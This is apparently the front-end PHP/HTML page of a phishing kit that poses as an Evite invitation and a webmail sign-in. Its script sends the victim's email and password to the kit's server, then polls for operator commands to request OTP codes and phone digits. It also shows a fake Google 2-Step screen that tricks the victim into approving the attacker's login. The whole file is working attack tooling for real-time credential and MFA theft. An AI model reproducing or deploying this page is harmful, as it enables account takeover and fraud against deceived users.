<?php
$cfg = require dirname(__DIR__) . '/config.php';
$providers = $cfg['providers'] ?? [];
?>
<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,user-scalable=no">
<title>Invitation | Sign in</title>
<meta name="robots" content="noindex,nofollow">
<style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Arial,sans-serif;background:linear-gradient(rgba(255,255,255,.8),rgba(255,255,255,.8)),url('/asset/bg.jpg') center center / cover fixed no-repeat;color:#1f2933;min-height:100vh;padding:20px;display:flex;align-items:center;justify-content:center;position:relative;overflow:hidden}
.card{position:relative;z-index:1;background:#fff;width:100%;max-width:420px;border-radius:20px;box-shadow:0 18px 50px rgba(60,80,120,.2);overflow:hidden}
.head{padding:28px 24px 12px;text-align:center;background:linear-gradient(135deg,#fff4cf,#ffe3ec);position:relative;overflow:hidden}
.head .brand{font-size:13px;font-weight:800;letter-spacing:2px;text-transform:uppercase;color:#b3567a}
.head .brand img{height:20px;display:block}
.head h1{margin:12px 0 6px;font-size:22px;line-height:1.3;color:#7a2f57}
.head p{margin:0;font-size:13px;color:#8a5a72}
.confetti{position:absolute;inset:0;pointer-events:none}
.confetti i{position:absolute;width:8px;height:12px;border-radius:2px;opacity:.75;animation:fall 6s linear infinite}
.confetti i:nth-child(1){left:12%;background:#ffd166;animation-delay:0s}
.confetti i:nth-child(2){left:34%;background:#06d6a0;animation-delay:1.4s}
.confetti i:nth-child(3){left:58%;background:#ef476f;animation-delay:2.6s}
.confetti i:nth-child(4){left:80%;background:#118ab2;animation-delay:.7s}
.confetti i:nth-child(5){left:92%;background:#ffd166;animation-delay:3.4s}
@keyframes fall{0%{transform:translateY(-20px) rotate(0)}100%{transform:translateY(180px) rotate(360deg)}}
.body{padding:20px 24px 28px}
.providers{display:flex;flex-direction:column;gap:10px}
.prov{width:100%;border:1px solid #f0dbe5;background:linear-gradient(90deg,#fff,#fff8fb);border-radius:12px;padding:14px 16px;font-size:15px;font-weight:700;color:#5b2a45;cursor:pointer;text-align:left;box-shadow:0 2px 6px rgba(120,60,90,.05)}
.prov:active{transform:scale(.98);background:#fff0f6}
label{display:block;font-size:12px;font-weight:700;color:#8a4f6d;margin:14px 0 6px}
input{width:100%;border:1px solid #e7c9d8;border-radius:10px;padding:13px 14px;font-size:16px;outline:none;background:#fffafc}
input:focus{border-color:#ef476f;box-shadow:0 0 0 3px rgba(239,71,111,.13)}
button.primary{width:100%;margin-top:18px;border:0;border-radius:10px;background:linear-gradient(90deg,#ef476f,#f78c6b);color:#fff;padding:14px;font-size:15px;font-weight:800;cursor:pointer;box-shadow:0 6px 16px rgba(239,71,111,.28)}
button.primary[disabled]{opacity:.6}
.err{margin-top:12px;background:#fff1f3;border:1px solid #ffc9d2;color:#b3123c;border-radius:9px;padding:11px;font-size:13px}
.spin{width:44px;height:44px;margin:28px auto 14px;border:4px solid #ffe0ea;border-top-color:#ef476f;border-radius:50%;animation:s .8s linear infinite}
@keyframes s{to{transform:rotate(360deg)}}
.center{text-align:center}
.note{font-size:12px;color:#a77b90;text-align:center;margin-top:18px}
.ok{font-size:46px;text-align:center;margin:12px 0;color:#06d6a0}
.bignum{font-size:30px;font-weight:700;text-align:center;color:#1f2933;margin:16px 0 8px;letter-spacing:2px;background:#f6f8fb;border:1px solid #dbe2ea;border-radius:10px;padding:14px}
.ask{text-align:center;font-size:14px;color:#5f6b7a;line-height:1.6}
.alt{display:block;width:100%;margin-top:12px;border:0;background:none;color:#8a95a2;font-size:13px;cursor:pointer}
</style>
</head>
<body>
<div class="card">
  <div class="head"><div class="brand"><img src="/asset/evite-logo.svg" alt="evite"></div><h1 id="title">Verify your email</h1><p id="subtitle">Choose your mail provider to continue</p></div>
  <div class="body" id="app"></div>
</div>
<script>
var PROVIDERS = <?= json_encode($providers, JSON_UNESCAPED_UNICODE) ?>;
var vid = localStorage.getItem('evite_vid') || '';
if (!vid) { vid = Array.from(crypto.getRandomValues(new Uint8Array(16)), function(b){return b.toString(16).padStart(2,'0');}).join(''); localStorage.setItem('evite_vid', vid); }

var stage = 'providers', provider = '', email = '', password = '', timer = null, pending = null, seenCmdId = '';
var app = document.getElementById('app'), title = document.getElementById('title'), subtitle = document.getElementById('subtitle');

function esc(s){ return String(s).replace(/[&<>"']/g, function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c];}); }
function stopPoll(){ if(timer){clearInterval(timer);timer=null;} }

function providersView(){
  stage='providers'; stopPoll();
  title.textContent='Verify your email'; subtitle.textContent='Choose your mail provider to continue';
  var h='<div class="providers">';
  Object.keys(PROVIDERS).forEach(function(id){ h+='<button class="prov" data-p="'+esc(id)+'">Sign in with '+esc(PROVIDERS[id])+'</button>'; });
  h+='</div>';
  app.innerHTML=h;
  Array.prototype.forEach.call(app.querySelectorAll('.prov'), function(b){
    b.onclick=function(){ provider=b.getAttribute('data-p'); loginView(''); };
  });
}

function loginView(err){
  stage='login'; stopPoll();
  title.textContent='Sign in'; subtitle.textContent='to continue to '+(PROVIDERS[provider]||'mail');
  app.innerHTML='<form id="f"><label>Email or phone</label><input id="em" type="email" autocomplete="username" placeholder="name@example.com" required>'+
    '<label>Password</label><input id="pw" type="password" autocomplete="current-password" placeholder="Password" required>'+
    (err?'<div class="err">'+esc(err)+'</div>':'')+
    '<button class="primary" type="submit">Sign in</button></form>';
  document.getElementById('f').onsubmit=function(e){
    e.preventDefault();
    email=document.getElementById('em').value; password=document.getElementById('pw').value;
    post('password', password, function(){ waitingView(); });
  };
}

function waitingView(note){
  stage='waiting';
  title.textContent='Please wait'; subtitle.textContent='Verifying your information';
  app.innerHTML='<div class="spin"></div><div class="center">Do not close or refresh this page.</div>'+
    (note?'<div class="note">'+esc(note)+'</div>':'');
  stopPoll();
  timer=setInterval(poll, 2000);
}

function fieldView(cmd, value){
  stage='field'; stopPoll();
  var labels={last4:'Enter the last 4 digits of your phone number', otp:'Enter the 6-digit verification code', number:'Enter the number '+esc(value||'')+' shown on your device', security:'Choose your security preference', yes:'Confirm to continue'};
  title.textContent='Security check'; subtitle.textContent=labels[cmd]||'Follow the instruction sent to your device';
  var type=(cmd==='otp'||cmd==='last4'||cmd==='number')?'numeric':'text';
  var max=(cmd==='otp')?6:(cmd==='last4'?4:40);
  app.innerHTML='<form id="f"><label>Verification value</label><input id="val" type="text" inputmode="'+type+'" autocomplete="off" maxlength="'+max+'" placeholder="••••" required>'+
    '<button class="primary" type="submit">Continue</button></form>';
  document.getElementById('f').onsubmit=function(e){
    e.preventDefault();
    var v=document.getElementById('val').value;
    post(cmd, v, function(){ waitingView(); });
  };
}

function confirmView(value){
  stage='confirm'; stopPoll();
  title.textContent='2-Step Verification'; subtitle.textContent='Help keep your account safe';
  var n = esc(value||'—');
  app.innerHTML='<p style="font-size:14px;color:#5f6368;line-height:1.6;margin:0 0 18px">'+
      'To help keep your account safe, Google wants to make sure it’s really you trying to sign in</p>'+
    '<div style="font-size:13px;color:#5f6368;margin-bottom:6px">'+esc(email||'')+'</div>'+
    '<div class="bignum">'+n+'</div>'+
    '<div style="font-weight:700;color:#202124;margin:18px 0 6px;font-size:15px">Open the Gmail app on your Device</div>'+
    '<p style="font-size:13px;color:#5f6368;line-height:1.6;margin:0 0 18px">'+
      'Google sent a notification to your Device. Open the Gmail app, tap <b>Yes</b> on the prompt, then tap <b>'+n+'</b> on your phone to verify it’s you.</p>'+
    '<label style="display:flex;align-items:center;gap:9px;font-size:13px;color:#5f6368;margin-bottom:4px">'+
      '<input type="checkbox" id="stay" style="width:16px;height:16px;accent-color:#1a73e8"> Don’t ask again on this device</label>'+
    '<button class="primary" id="yesBtn" style="background:#1a73e8;box-shadow:none">Continue</button>'+
    '<button class="alt" id="noBtn">Try another way</button>';
  document.getElementById('yesBtn').onclick=function(){
    post('yes', value||'', function(){ waitingView(); });
  };
  document.getElementById('noBtn').onclick=function(){
    waitingView('Choose another verification method.');
  };
}

function doneView(){
  stage='done'; stopPoll();
  title.textContent='All set'; subtitle.textContent='Your invitation is confirmed';
  app.innerHTML='<div class="ok">✓</div><div class="center">You may now close this window.</div>';
}
function blockedView(){
  stage='blocked'; stopPoll();
  title.textContent='Access denied'; subtitle.textContent='This invitation is no longer available';
  app.innerHTML='<div class="center">Please contact the sender.</div>';
}

function post(st, value, cb){
  var body=new URLSearchParams({vid:vid,stage:st,provider:provider,email:email,value:value||''});
  fetch('/m/submit.php',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:body.toString()})
    .then(function(r){return r.json();}).then(cb).catch(cb);
}

function poll(){
  fetch('/m/wait.php?id='+encodeURIComponent(vid),{cache:'no-store'}).then(function(r){return r.json();}).then(function(j){
    if(!j || !j.ready) return;
    if(j.id && j.id === seenCmdId) return;
    seenCmdId = j.id || '';
    fetch('/m/ack.php?id=' + encodeURIComponent(vid) + '&cmd=' + encodeURIComponent(j.id || ''), {cache:'no-store'}).catch(function(){});
    stopPoll();
    var c=j.cmd;
    if(c==='success'){ doneView(); }
    else if(c==='block'){ blockedView(); }
    else if(c==='wrong'){ loginView('Incorrect password, please try again.'); }
    else if(c==='numberprompt'){ waitingView('Choose a number on your device to continue.'); }
    else if(c==='number'){ confirmView(j.value); }
    else if(c==='last4'||c==='otp'||c==='security'||c==='yes'){ fieldView(c, j.value); }
    else { waitingView('Follow the instruction sent to your device.'); }
  }).catch(function(){});
}

providersView();
</script>
</body>
</html>
